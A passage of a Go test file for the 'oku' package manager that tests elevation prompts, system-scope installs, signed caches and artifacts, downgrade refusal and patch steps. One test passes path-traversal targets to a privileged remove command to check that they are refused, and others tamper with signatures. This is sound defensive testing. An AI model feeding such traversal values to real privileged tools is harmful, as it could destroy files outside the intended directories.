		t.Fatalf("want one elevated command, got %v", *elevated)
	}

	_, err = m.run(t, "", "sync")
	must(t, err)

	entries, err := os.ReadDir(filepath.Join(root, "store"))
	must(t, err)

	if len(entries) != 1 {
		t.Fatalf("sync did not install into the shared root: %v", entries)
	}

	target, err := filepath.EvalSymlinks(m.profile("bin", "tool"))
	must(t, err)

	resolved, err := filepath.EvalSymlinks(root)
	must(t, err)

	if !strings.HasPrefix(target, resolved) {
		t.Fatalf("the profile points at %s, outside the shared root", target)
	}

	_, err = m.run(t, "", "gc", "--keep", "1")
	must(t, err)

	if left := m.storeEntries(t); len(left) != 0 {
		t.Fatalf("gc kept the old copies in the data directory: %v", left)
	}
}

func TestB98UninstallNamesTheSharedRootAndAsksBeforeElevating(t *testing.T) {
	m := newMachine(t)
	root, elevated := m.sharedRoot(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "setup", "--system", "--yes")
	must(t, err)
	_, err = m.run(t, "", "add", ref)
	must(t, err)

	*elevated = nil

	out, err := m.run(t, "y\nn\n", "self", "uninstall")
	must(t, err)

	if len(*elevated) != 0 {
		t.Fatalf("declining still elevated: %v", *elevated)
	}

	if !strings.Contains(out, "left in place") || !strings.Contains(out, root) {
		t.Fatalf("uninstall did not print what is left:\n%s", out)
	}

	if entries, _ := os.ReadDir(root); len(entries) != 0 || exists(m.data) {
		t.Fatalf("declining left user-scope files behind: %v", entries)
	}

	m2 := newMachine(t)
	root, elevated = m2.sharedRoot(t)

	_, err = m2.run(t, "", "setup", "--system", "--yes")
	must(t, err)
	_, err = m2.run(t, "y\ny\n", "self", "uninstall")
	must(t, err)

	if exists(root) || len(*elevated) != 2 {
		t.Fatalf("accepting did not remove %s: %v", root, *elevated)
	}
}

func TestB415SystemApplyTakesATargetOnlyDirectlyInTheSystemDirectories(t *testing.T) {
	m := newMachine(t)
	dirs, _ := m.systemScope(t)

	// The directory above the apps directory holds something that is not oku's.
	must(t, os.MkdirAll(dirs.Apps, 0o755))
	keep := filepath.Join(filepath.Dir(dirs.Apps), "keep")
	must(t, os.WriteFile(keep, []byte("mine"), 0o644))

	// The last target is clean, and only being outside the apps directory refuses
	// it.
	for _, target := range []string{dirs.Apps + "/..", dirs.Apps + "/.", dirs.Apps + "/x/../..", keep} {
		change, err := json.Marshal(map[string]any{"Item": map[string]string{"Kind": "app", "Target": target}})
		must(t, err)

		if _, err := m.run(t, "", "system-apply", "remove", string(change)); err == nil {
			t.Fatalf("system-apply took %s", target)
		}
	}

	if !exists(keep) {
		t.Fatal("system-apply deleted a file above the apps directory")
	}
}

// systemScope gives the machine throwaway system directories and an Elevate that
// runs "oku system-apply" in this process, as sudo would run it as root.
func (m *machine) systemScope(t *testing.T) (expose.Dirs, *int) {
	t.Helper()

	base := filepath.Join(filepath.Dir(m.fixtures), "system")
	dirs := expose.Dirs{Apps: filepath.Join(base, "apps"), Fonts: filepath.Join(base, "fonts")}
	elevations := new(int)

	m.opts.SystemDirs = &dirs
	m.opts.Elevate = func(_ context.Context, argv []string) error {
		*elevations++

		_, err := m.run(t, "", argv[1:]...)

		return err
	}

	return dirs, elevations
}

func TestB75SystemScopeItemsChangeOnlyWithTheFlagAndAfterAQuestion(t *testing.T) {
	m := newMachine(t)
	dirs, elevations := m.systemScope(t)
	font := filepath.Join(dirs.Fonts, "Test.ttf")
	userFont := func() string { _, path := m.exposedPaths(); return path }()
	ref := m.desktopManifest(t)

	out, err := m.run(t, "y\n", "add", ref, "--system")
	must(t, err)

	if !strings.Contains(out, "administrator rights") || !strings.Contains(out, font) {
		t.Fatalf("add --system did not name what it writes:\n%s", out)
	}

	if !exists(font) || exists(userFont) {
		t.Fatalf("the font should be in system scope only:\n%s", out)
	}

	list, err := os.ReadFile(filepath.Join(m.config, "oku.toml"))
	must(t, err)

	if !strings.Contains(string(list), "system = true") {
		t.Fatalf("the list does not record system scope:\n%s", list)
	}

	before := *elevations

	out, err = m.run(t, "", "remove", "foo")
	must(t, err)

	if *elevations != before || !exists(font) {
		t.Fatalf("remove elevated without --system:\n%s", out)
	}

	if !strings.Contains(out, "oku sync --system") || !strings.Contains(out, font) {
		t.Fatalf("remove did not say what it left unchanged:\n%s", out)
	}

	out, err = m.run(t, "n\n", "sync", "--system")
	must(t, err)

	if *elevations != before || !exists(font) {
		t.Fatalf("answering no still elevated:\n%s", out)
	}

	// --yes answers the question, as a script without a terminal needs.
	_, err = m.run(t, "", "sync", "--system", "--yes")
	must(t, err)

	if exists(font) {
		t.Fatal("sync --system --yes left the font behind")
	}
}

func TestB444AnAppIsRemovedOnlyOnceItsSystemExtensionIsOff(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("system extensions are macOS only")
	}

	m := newMachine(t)
	dirs, elevations := m.systemScope(t)
	app := filepath.Join(dirs.Apps, "Tool.app")

	on := true
	m.opts.ActiveExtensions = func() ([]string, error) {
		if on {
			return []string{"dev.oku.tool.extension"}, nil
		}

		return nil, nil
	}

	withExtension := func(echo string) string {
		return m.manifest(t, "tool", map[string]string{
			"Tool.app/Contents/MacOS/tool": "#!/bin/sh\necho " + echo + "\n",
			"Tool.app/Contents/Library/SystemExtensions/dev.oku.tool.extension.systemextension/Contents/Info.plist": `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict><key>CFBundleIdentifier</key><string>dev.oku.tool.extension</string></dict></plist>`,
		}, "bin = [\"Tool.app/Contents/MacOS/tool\"]\napp = [\"Tool.app\"]\n")
	}

	ref := withExtension("one")
	if out, err := m.run(t, "y\n", "add", ref, "--system"); err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	// A new version replaces the app, and its extension with it on launch.
	withExtension("two")

	if out, err := m.run(t, "y\n", "update", "--system"); err != nil || m.toolOutput(t) != "two" {
		t.Fatalf("update of an app with a system extension: %v\n%s", err, out)
	}

	_, err := m.run(t, "", "remove", "tool")
	must(t, err)

	before := *elevations

	out, err := m.run(t, "y\n", "sync", "--system")
	if err == nil || !strings.Contains(err.Error(), "dev.oku.tool.extension") {
		t.Fatalf("sync removed an app whose system extension is on: %v\n%s", err, out)
	}

	if !exists(app) || *elevations != before || strings.Contains(out, "continue?") {
		t.Fatalf("the refusal changed something or came after the question:\n%s", out)
	}

	// The user turns the extension off from the app.
	on = false

	if out, err := m.run(t, "y\n", "sync", "--system"); err != nil || exists(app) {
		t.Fatalf("sync once the extension is off: %v\n%s", err, out)
	}
}

func TestB75SystemServiceNeedsTheFlagToStart(t *testing.T) {
	m := newMachine(t)
	_, elevations := m.systemScope(t)

	_, err := m.run(t, "y\n", "add", m.serviceManifest(t), "--system", "--service")
	must(t, err)

	if got := m.services.state["food"]; got == nil || !got.enabled {
		t.Fatalf("the system service is not enabled: %+v", got)
	}

	before := *elevations

	if _, err := m.run(t, "", "service", "stop", "food"); err == nil || *elevations != before {
		t.Fatal("service stop elevated without --system")
	}

	out, err := m.run(t, "", "service", "stop", "food", "--system")
	must(t, err)

	if m.services.state["food"].running || !strings.Contains(out, "system scope") {
		t.Fatalf("service stop --system did not stop it:\n%s", out)
	}
}

func TestB427ASystemServiceRunsAsTheUserUnlessTheListSaysRoot(t *testing.T) {
	m := newMachine(t)
	m.systemScope(t)

	me, err := user.Current()
	must(t, err)

	out, err := m.run(t, "y\n", "add", m.serviceManifest(t), "--system", "--service")
	must(t, err)

	if got := m.services.state["food"]; got == nil || got.def.User != me.Username ||
		!strings.Contains(out, "running as "+me.Username) {
		t.Fatalf("the system service should run as %s: %+v\n%s", me.Username, got, out)
	}

	listPath := filepath.Join(m.config, "oku.toml")
	listed, err := os.ReadFile(listPath)
	must(t, err)
	must(t, os.WriteFile(listPath,
		[]byte(strings.Replace(string(listed), "system = true", `system = true, run_as = "root"`, 1)), 0o644))

	out, err = m.run(t, "y\n", "sync", "--system")
	must(t, err)

	if got := m.services.state["food"]; got == nil || got.def.User != "" ||
		!strings.Contains(out, `run_as = "root"`) || !strings.Contains(out, "running as root") {
		t.Fatalf("run_as = root should run the service as root and say so: %+v\n%s", got, out)
	}

	must(t, os.WriteFile(listPath,
		[]byte(strings.Replace(string(listed), "system = true", `system = true, run_as = "admin"`, 1)), 0o644))

	if _, err := m.run(t, "", "sync"); err == nil || !strings.Contains(err.Error(), "run_as") {
		t.Fatalf("want run_as = admin refused, got %v", err)
	}
}

func TestB459AddingAPackageAgainKeepsItsRunAs(t *testing.T) {
	m := newMachine(t)
	m.systemScope(t)

	ref := m.serviceManifest(t)
	_, err := m.run(t, "y\n", "add", ref, "--system", "--service")
	must(t, err)

	listPath := filepath.Join(m.config, "oku.toml")
	listed, err := os.ReadFile(listPath)
	must(t, err)
	must(t, os.WriteFile(listPath,
		[]byte(strings.Replace(string(listed), "system = true", `system = true, run_as = "root"`, 1)), 0o644))

	// run_as has no flag, so adding the package again in system scope keeps it.
	if out, err := m.run(t, "y\n", "add", ref, "--system", "--service"); err != nil {
		t.Fatalf("add again: %v\n%s", err, out)
	}

	if got, _ := os.ReadFile(listPath); !strings.Contains(string(got), `run_as = "root"`) {
		t.Fatalf("add dropped run_as:\n%s", got)
	}

	// Out of system scope run_as means nothing, and it goes with system = true.
	_, err = m.run(t, "y\n", "add", ref, "--service")
	must(t, err)

	if got, _ := os.ReadFile(listPath); strings.Contains(string(got), "run_as") {
		t.Fatalf("run_as stayed on an entry outside system scope:\n%s", got)
	}
}

func TestB98UninstallLeavesSystemItemsWhenElevationIsDeclined(t *testing.T) {
	m := newMachine(t)
	dirs, _ := m.systemScope(t)
	font := filepath.Join(dirs.Fonts, "Test.ttf")
	ref := m.desktopManifest(t)

	_, err := m.run(t, "y\n", "add", ref, "--system")
	must(t, err)

	out, err := m.run(t, "y\nn\n", "self", "uninstall")
	must(t, err)

	if !exists(font) || exists(m.data) {
		t.Fatalf("declining should remove user scope only:\n%s", out)
	}

	if !strings.Contains(out, "left in place") || !strings.Contains(out, font) {
		t.Fatalf("uninstall did not print what is left:\n%s", out)
	}

	m2 := newMachine(t)
	dirs, _ = m2.systemScope(t)

	_, err = m2.run(t, "y\n", "add", m2.desktopManifest(t), "--system")
	must(t, err)
	_, err = m2.run(t, "y\ny\n", "self", "uninstall")
	must(t, err)

	if exists(filepath.Join(dirs.Fonts, "Test.ttf")) {
		t.Fatal("accepting left the system font behind")
	}
}

// cachedManifest writes a manifest that only builds from source. Its text is the
// same on every machine, so its store hash is too.
func (m machine) cachedManifest(t *testing.T, relocatable bool, step string) string {
	t.Helper()

	path := filepath.Join(m.fixtures, "cached.toml")
	must(t, os.WriteFile(path, fmt.Appendf(
		nil,
		"[package]\nname = \"tool\"\nrelocatable = %t\n[version]\nvalue = \"1.0.0\"\n[build]\n%s%s",
		relocatable, step, installTool,
	), 0o644))

	return path
}

// publisher builds the manifest on its own machine and pushes it to a cache
// directory. It returns the directory and the public key.
func publisher(t *testing.T, relocatable bool) (dir, key string) {
	t.Helper()

	m := newMachine(t)
	dir = filepath.Join(filepath.Dir(m.fixtures), "served")

	out, err := m.run(t, "", "key", "generate")
	must(t, err)

	key = strings.TrimSpace(out[strings.LastIndex(out, "oku key trust ")+len("oku key trust "):])

	_, err = m.run(t, "", "add", m.cachedManifest(t, relocatable, writeTool), "--yes")
	must(t, err)

	if listed, _ := m.run(t, "", "key", "list"); !strings.Contains(listed, key) {
		t.Fatalf("key list does not show the generated key:\n%s", listed)
	}

	out, err = m.run(t, "", "cache", "push", dir)
	must(t, err)

	if !strings.Contains(out, "pushed tool-1.0.0-") {
		t.Fatalf("push did not report the entry:\n%s", out)
	}

	return dir, key
}

func TestB85TrustedCacheEntryIsUsedAndNothingIsBuilt(t *testing.T) {
	dir, key := publisher(t, true)
	m := newMachine(t)

	_, err := m.run(t, "", "cache", "add", dir)
	must(t, err)
	_, err = m.run(t, "", "key", "trust", key)
	must(t, err)

	// Without --yes a non-interactive add refuses to build, so success means
	// that no build step ran.
	out, err := m.run(t, "", "add", m.cachedManifest(t, true, writeTool))
	if err != nil {
		t.Fatalf("add from the cache: %v\n%s", err, out)
	}

	if !strings.Contains(out, "came from a cache") || m.toolOutput(t) != "built 1.0.0" {
		t.Fatalf("the package did not come from the cache:\n%s", out)
	}
}

func TestB86UnsignedInvalidOrUntrustedCacheEntryIsIgnoredAndThePackageBuilds(t *testing.T) {
	dir, key := publisher(t, true)

	untrusting := newMachine(t)
	_, err := untrusting.run(t, "", "cache", "add", dir)
	must(t, err)

	out, err := untrusting.run(t, "", "add", untrusting.cachedManifest(t, true, writeTool), "--yes")
	must(t, err)

	if !strings.Contains(out, "no trusted key signed it") || strings.Contains(out, "came from") {
		t.Fatalf("an entry from an untrusted key was not ignored:\n%s", out)
	}

	// A changed trusted comment keeps the key ID of the trusted key, so only the
	// check of the signature itself makes oku ignore the entry.
	signatures, err := filepath.Glob(filepath.Join(dir, "*.minisig"))
	must(t, err)

	signed, err := os.ReadFile(signatures[0])
	must(t, err)
	must(t, os.WriteFile(signatures[0], bytes.Replace(
		signed, []byte("\ntrusted comment: "), []byte("\ntrusted comment: changed "), 1,
	), 0o644))

	invalid := newMachine(t)
	_, err = invalid.run(t, "", "cache", "add", dir)
	must(t, err)
	_, err = invalid.run(t, "", "key", "trust", key)
	must(t, err)

	out, err = invalid.run(t, "", "add", invalid.cachedManifest(t, true, writeTool), "--yes")
	must(t, err)

	if !strings.Contains(out, "no trusted key signed it") || strings.Contains(out, "came from") {
		t.Fatalf("an entry with an invalid signature was not ignored:\n%s", out)
	}

	must(t, os.Remove(signatures[0]))

	unsigned := newMachine(t)
	_, err = unsigned.run(t, "", "cache", "add", dir)
	must(t, err)
	_, err = unsigned.run(t, "", "key", "trust", key)
	must(t, err)

	out, err = unsigned.run(t, "", "add", unsigned.cachedManifest(t, true, writeTool), "--yes")
	must(t, err)

	if !strings.Contains(out, "has no signature") || unsigned.toolOutput(t) != "built 1.0.0" {
		t.Fatalf("an unsigned entry was not ignored:\n%s", out)
	}
}

func TestB87PushRefusesAnImpurePackage(t *testing.T) {
	m := newMachine(t)
	m.opts.Interactive = yes()

	_, err := m.run(t, "", "key", "generate")
	must(t, err)

	impure := strings.Replace(writeTool, "shell = ", "network = true\nshell = ", 1)
	_, err = m.run(t, "y\n", "add", m.cachedManifest(t, true, impure))
	must(t, err)

	_, err = m.run(t, "", "cache", "push", filepath.Join(m.fixtures, "served"))
	if err == nil || !strings.Contains(err.Error(), "network access") {
		t.Fatalf("want a refusal for the impure package, got %v", err)
	}
}

func TestB88NonRelocatableEntryFromAnotherStoreRootIsNotUsed(t *testing.T) {
	dir, key := publisher(t, false)
	m := newMachine(t)

	_, err := m.run(t, "", "cache", "add", dir)
	must(t, err)
	_, err = m.run(t, "", "key", "trust", key)
	must(t, err)

	out, err := m.run(t, "", "add", m.cachedManifest(t, false, writeTool), "--yes")
	must(t, err)

	if strings.Contains(out, "came from a cache") {
		t.Fatalf("a package built under another store root was substituted:\n%s", out)
	}
}

// signedManifest writes a manifest with the signing key public, or with none when
// public is empty. It writes the artifact and the artifact's signature by secret,
// with the trusted comment minisign writes, which names the file.
func (m machine) signedManifest(
	t *testing.T,
	public string,
	secret minisign.PrivateKey,
	legacy bool,
) string {
	t.Helper()

	return m.signedManifestWith(t, public, secret, legacy, "timestamp:1790000000\tfile:tool.tar.gz")
}

func (m machine) signedManifestWith(
	t *testing.T,
	public string,
	secret minisign.PrivateKey,
	legacy bool,
	comment string,
) string {
	t.Helper()

	archive, _ := m.archive(t, "tool", map[string]string{"tool": script})
	data, err := os.ReadFile(archive)
	must(t, err)
	// SignWithComments writes the legacy kind of signature, and a Reader the
	// current kind.
	signature := minisign.SignWithComments(secret, data, comment, "")
	if !legacy {
		reader := minisign.NewReader(bytes.NewReader(data))
		_, err = io.Copy(io.Discard, reader)
		must(t, err)

		signature = reader.SignWithComments(secret, comment, "")
	}

	must(t, os.WriteFile(archive+".minisig", signature, 0o644))

	key := ""
	if public != "" {
		key = fmt.Sprintf("signing_key = %q\n", public)
	}

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, fmt.Appendf(
		nil,
		"[package]\nname = \"tool\"\n%s[version]\nvalue = \"1.2.3\"\n"+
			"[[artifact]]\nurl = \"file://%s\"\nbin = [\"tool\"]\n", key, archive,
	), 0o644))

	return path
}

func TestB424ASignedArtifactMustBeSignedForThisFileOrVersion(t *testing.T) {
	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	for comment, ok := range map[string]bool{
		"timestamp:1790000000\tfile:tool.tar.gz":  true,
		"tool 1.2.3":                              true,
		"timestamp:1790000000\tfile:tool-old.tgz": false,
		"tool 1.2.30":                             false,
		"timestamp:1790000000":                    false,
	} {
		m := newMachine(t)

		_, err := m.run(t, "", "add", m.signedManifestWith(t, public.String(), secret, false, comment))
		if ok && err != nil {
			t.Fatalf("a signature with the comment %q should pass: %v", comment, err)
		}

		if !ok && (err == nil || !strings.Contains(err.Error(), "names neither")) {
			t.Fatalf("a signature with the comment %q should be refused, got %v", comment, err)
		}
	}
}

func TestB539ANewerVersionWhoseSignatureIsOlderStops(t *testing.T) {
	m := newMachine(t)

	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	// release writes version's tool.tar.gz, signed at the unix time at with
	// minisign's own comment, which names the file and not the version.
	release := func(version string, at int) string {
		archive, _ := m.archive(t, "tool-"+version, map[string]string{"tool": "#!/bin/sh\necho " + version + "\n"})
		data, err := os.ReadFile(archive)
		must(t, err)

		dir := filepath.Join(m.fixtures, "v"+version)
		must(t, os.MkdirAll(dir, 0o755))

		file := filepath.Join(dir, "tool.tar.gz")
		must(t, os.WriteFile(file, data, 0o644))

		comment := fmt.Sprintf("timestamp:%d\tfile:tool.tar.gz", at)
		must(t, os.WriteFile(file+".minisig", minisign.SignWithComments(secret, data, comment, ""), 0o644))

		return file
	}

	ref := filepath.Join(m.fixtures, "tool.toml")
	serve := func(version, file string) {
		must(t, os.WriteFile(ref, fmt.Appendf(nil,
			"[package]\nname = \"tool\"\nsigning_key = %q\n[version]\nvalue = %q\n"+
				"[[artifact]]\nurl = \"file://%s\"\nbin = [\"tool\"]\n", public.String(), version, file,
		), 0o644))
	}

	old := release("1.0.0", 1_700_000_000)
	serve("2.0.0", release("2.0.0", 1_800_000_000))

	_, err = m.run(t, "", "add", ref)
	must(t, err)

	// A manifest that names 3.0.0 but serves the file of 1.0.0, which the same
	// key signed earlier.
	serve("3.0.0", old)

	if _, err := m.run(t, "", "update", "tool"); err == nil || !strings.Contains(err.Error(), "--accept-weaker-check") {
		t.Fatalf("want an older signature for a newer version refused, got %v", err)
	}

	if got := m.toolOutput(t); got != "2.0.0" {
		t.Fatalf("tool printed %q, want the locked 2.0.0", got)
	}

	serve("3.0.0", release("3.0.0", 1_900_000_000))

	if out, err := m.run(t, "", "update", "tool"); err != nil {
		t.Fatalf("update to a release signed later: %v\n%s", err, out)
	}

	// A fix to an older line, signed later than the release above it.
	serve("4.0.0", old)

	if out, err := m.run(t, "", "update", "tool", "--accept-weaker-check"); err != nil {
		t.Fatalf("--accept-weaker-check should take the older signature: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("tool printed %q, want the accepted file", got)
	}
}

func TestB89SigningKeyVerifiesArtifactsAndAChangedKeyStopsUntilAccepted(t *testing.T) {
	m := newMachine(t)

	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)
	otherPublic, otherSecret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	if _, err := m.run(
		t,
		"",
		"add",
		m.signedManifest(t, public.String(), otherSecret, false),
	); err == nil ||
		!strings.Contains(err.Error(), "is not signed by") {
		t.Fatalf("want a refusal for an artifact the key did not sign, got %v", err)
	}

	if len(m.storeEntries(t)) != 0 {
		t.Fatal("a package with a bad signature reached the store")
	}

	ref := m.signedManifest(t, public.String(), secret, false)

	out, err := m.run(t, "", "add", ref)
	must(t, err)

	if strings.Contains(out, "first download") {
		t.Fatalf("a signed artifact should not be trust on first use:\n%s", out)
	}

	lockText, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(lockText), public.String()) {
		t.Fatalf("the lock does not pin the signing key:\n%s", lockText)
	}

	m.signedManifest(t, otherPublic.String(), otherSecret, false)

	// sync stops first because the manifest changed since oku.lock was written (B13).
	if _, err := m.run(t, "", "sync"); err == nil {
		t.Fatal("sync accepted a changed signing key")
	}

	if _, err := m.run(t, "", "update"); err == nil || !strings.Contains(err.Error(), "pinned the signing key") {
		t.Fatalf("want update to refuse the changed signing key, got %v", err)
	}

	m.signedManifest(t, "", secret, false)

	if _, err := m.run(
		t,
		"",
		"update",
	); err == nil ||
		!strings.Contains(err.Error(), "--accept-key --accept-weaker-check") {
		t.Fatalf("want a refusal that names both flags for a dropped key, got %v", err)
	}

	m.signedManifest(t, otherPublic.String(), otherSecret, true)

	_, err = m.run(t, "", "update", "--accept-key")
	must(t, err)

	lockText, err = os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(lockText), otherPublic.String()) {
		t.Fatalf("the lock does not pin the accepted key:\n%s", lockText)
	}
}

func TestB90ShellRunsWithThePackagesOnPathAndChangesNothing(t *testing.T) {
	m := newMachine(t)
	kept := m.manifest(t, "kept", map[string]string{"kept": script}, `bin = ["kept"]`)

	_, err := m.run(t, "", "add", kept)
	must(t, err)

	before := m.snapshot(t)
	ref := m.envManifest(t, "tool", "TOOL_HOME")

	out, err := m.run(
		t,
		"",
		"shell",
		ref,
		"--yes",
		"--",
		"sh",
		"-c",
		`command -v tool; echo "home=$TOOL_HOME"`,
	)
	if err != nil {
		t.Fatalf("shell: %v\n%s", err, out)
	}

	if !strings.Contains(out, filepath.Join(m.data, "store")) || strings.Contains(out, "home=\n") {
		t.Fatalf("the command did not see the package on PATH with its env:\n%s", out)
	}

	if after := m.snapshot(t); after != before {
		t.Fatalf("shell changed the list, the lock or the profile:\n%s\nwas\n%s", after, before)
	}

	if exists(m.profile("bin", "tool")) {
		t.Fatal("shell linked the package into the profile")
	}

	_, err = m.run(t, "", "shell", ref, "--", "sh", "-c", "exit 7")

	var exit cli.ExitError
	if !errors.As(err, &exit) || exit.Code != 7 {
		t.Fatalf("want the command's exit code 7, got %v", err)
	}
}

func TestB72MsiIsRefusedWithAReasonOffWindows(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows unpacks an msi, and the live test on the Windows runner covers it")
	}

	m := newMachine(t)
	msi := filepath.Join(m.fixtures, "tool.msi")
	must(
		t,
		os.WriteFile(
			msi,
			append([]byte{0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1}, make([]byte, 600)...),
			0o644,
		),
	)

	ref := m.rawManifest(
		t,
		"tool",
		fmt.Sprintf("[[artifact]]\nurl = \"file://%s\"\nbin = [\"tool.exe\"]\n", msi),
	)

	_, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "on Windows only") {
		t.Fatalf("want a refusal that says msi needs Windows, got %v", err)
	}

	if len(m.storeEntries(t)) != 0 {
		t.Fatal("a refused msi left something in the store")
	}
}

func TestB91DoctorReportsTheSetupAndItsProblems(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	bin := filepath.Dir(m.profile("bin", "tool"))
	t.Setenv("PATH", bin+string(os.PathListSeparator)+"/usr/bin:/bin")

	out, err := m.run(t, "", "doctor")
	if err != nil {
		t.Fatalf("doctor found a problem on a healthy machine: %v\n%s", err, out)
	}

	for _, want := range []string{filepath.Join(m.data, "store"), "sandbox", "shell hook", "is on PATH", "points at a file in the store"} {
		if !strings.Contains(out, want) {
			t.Fatalf("doctor does not report %q:\n%s", want, out)
		}
	}

	// A program of the same name earlier on PATH, and a store path that is gone.
	shadow := filepath.Join(filepath.Dir(m.fixtures), "shadow")
	must(t, os.MkdirAll(shadow, 0o755))
	must(t, os.WriteFile(filepath.Join(shadow, "tool"), []byte(script), 0o755))
	t.Setenv("PATH", shadow+string(os.PathListSeparator)+bin)

	for _, entry := range m.storeEntries(t) {
		must(t, removeAll(filepath.Join(m.data, "store", entry)))
	}

	out, err = m.run(t, "", "doctor")
	if err == nil {
		t.Fatalf("doctor found nothing wrong:\n%s", out)
	}

	for _, want := range []string{"runs in place of oku's tool", "is missing", "does not exist"} {
		if !strings.Contains(out, want) {
			t.Fatalf("doctor does not report %q:\n%s", want, out)
		}
	}

	t.Setenv("PATH", "/usr/bin:/bin")

	out, _ = m.run(t, "", "doctor")
	if !strings.Contains(out, "is not on PATH") {
		t.Fatalf("doctor does not say that the profile is missing from PATH:\n%s", out)
	}
}

func TestB103DataCommandsPrintJSON(t *testing.T) {
	m := newMachine(t)

	decode := func(args ...string) any {
		t.Helper()

		out, err := m.run(t, "", append(args, "--json")...)
		if err != nil && args[0] != "doctor" {
			t.Fatalf("%v: %v\n%s", args, err, out)
		}

		// doctor ends with its error line after the JSON when it found a problem.
		var value any
		if err := json.NewDecoder(strings.NewReader(out)).Decode(&value); err != nil {
			t.Fatalf("%v --json is not JSON: %v\n%s", args, err, out)
		}

		return value
	}

	for _, args := range [][]string{
		{"list"}, {"generations"}, {"source", "list"}, {"cache", "list"}, {"service", "list"},
		{"verify"}, {"outdated"},
	} {
		if list, ok := decode(args...).([]any); !ok || len(list) != 0 {
			t.Fatalf("%v --json on an empty machine should be [], got %v", args, list)
		}
	}

	_, err := m.run(t, "", "add", m.serviceManifest(t), "--service")
	must(t, err)

	listed := decode("list").([]any)[0].(map[string]any)
	if listed["name"] != "food" || listed["version"] != "1.2.3" || listed["service"] != true {
		t.Fatalf("list --json: %v", listed)
	}

	if info := decode("info", "food").(map[string]any); info["installed"] != "artifact" ||
		!strings.Contains(info["store_path"].(string), "food-1.2.3-") {
		t.Fatalf("info --json: %v", info)
	}

	// A missing in_list decodes to nil, which a comparison with "" would let pass.
	if why := decode("why", "food").(map[string]any); why["in_list"] == nil || why["in_list"] == "" {
		t.Fatalf("why --json: %v", why)
	}

	gens := decode("generations").([]any)
	if gen := gens[len(gens)-1].(map[string]any); gen["current"] != true ||
		gen["packages"].([]any)[0].(map[string]any)["name"] != "food" {
		t.Fatalf("generations --json: %v", gens)
	}

	services := decode("service", "list").([]any)[0].(map[string]any)
	if services["name"] != "food" || services["enabled"] != true || services["running"] != true {
		t.Fatalf("service list --json: %v", services)
	}

	if status := decode("service", "status", "food").(map[string]any); status["running"] != true {
		t.Fatalf("service status --json: %v", status)
	}

	if keys := decode("key", "list").(map[string]any); keys["trusted"] == nil {
		t.Fatalf("key list --json: %v", keys)
	}

	doctor := decode("doctor").(map[string]any)
	if len(doctor["checks"].([]any)) < 5 {
		t.Fatalf("doctor --json: %v", doctor)
	}
}

// patchedManifest builds a program from a source file that a patch step changes
// first. diff is the text of the patch file.
func (m machine) patchedManifest(t *testing.T, diff string) string {
	t.Helper()

	must(
		t,
		os.WriteFile(
			filepath.Join(m.fixtures, "tool.sh"),
			[]byte("#!/bin/sh\necho original\n"),
			0o644,
		),
	)
	must(t, os.WriteFile(filepath.Join(m.fixtures, "fix.patch"), []byte(diff), 0o644))

	sum := func(name string) string {
		data, err := os.ReadFile(filepath.Join(m.fixtures, name))
		must(t, err)

		digest := sha256.Sum256(data)

		return hex.EncodeToString(digest[:])
	}

	fetch := func(name string) string {
		return fmt.Sprintf(
			"[[build.step]]\nfetch = { url = \"file://%s\", sha256 = %q, to = %q }\n",
			filepath.Join(m.fixtures, name), sum(name), name,
		)
	}

	return m.buildManifest(t, false, "", fetch("tool.sh")+fetch("fix.patch")+
		"[[build.step]]\npatch = { file = \"fix.patch\" }\n"+
		"[[build.step]]\nrun = \"cp tool.sh tool && chmod +x tool\"\nshell = \"sh\"\n"+installTool)
}

func TestB104PatchStepChangesTheSourceAndAHunkThatDoesNotFitFailsTheBuild(t *testing.T) {
	m := newMachine(t)

	ref := m.patchedManifest(t, "diff --git a/tool.sh b/tool.sh\n--- a/tool.sh\n+++ b/tool.sh\n"+
		"@@ -1,2 +1,2 @@\n #!/bin/sh\n-echo original\n+echo patched\n")

	_, err := m.run(t, "", "add", ref, "--yes")
	must(t, err)

	if got := m.toolOutput(t); got != "patched" {
		t.Fatalf("the built program printed %q, so the patch was not applied", got)
	}

	other := newMachine(t)

	ref = other.patchedManifest(t, "diff --git a/tool.sh b/tool.sh\n--- a/tool.sh\n+++ b/tool.sh\n"+
		"@@ -1,2 +1,2 @@\n #!/bin/sh\n-echo something else\n+echo patched\n")

	_, err = other.run(t, "", "add", ref, "--yes")
	if err == nil || !strings.Contains(err.Error(), "does not fit tool.sh") {
		t.Fatalf("want a failure that names the file the patch does not fit, got %v", err)
	}

	if len(other.storeEntries(t)) != 0 {
		t.Fatal("a build with a failed patch left something in the store")
	}

	// A plain diff keeps its a/ and b/ prefixes, as it does for "patch -p1".
	plain := newMachine(t)
	ref = plain.patchedManifest(t, "--- a/tool.sh\n+++ b/tool.sh\n"+
		"@@ -1,2 +1,2 @@\n #!/bin/sh\n-echo original\n+echo patched\n")

	_, err = plain.run(t, "", "add", ref, "--yes")
	if err == nil || !strings.Contains(err.Error(), "strip removes them") {
		t.Fatalf("want a failure that suggests strip, got %v", err)
	}

	body, err := os.ReadFile(ref)
	must(t, err)
	must(t, os.WriteFile(ref, bytes.Replace(
		body,
		[]byte(`patch = { file = "fix.patch" }`),
		[]byte(`patch = { file = "fix.patch", strip = 1 }`),
		1,
	), 0o644))

	_, err = plain.run(t, "", "add", ref, "--yes")
	must(t, err)

	if got := plain.toolOutput(t); got != "patched" {
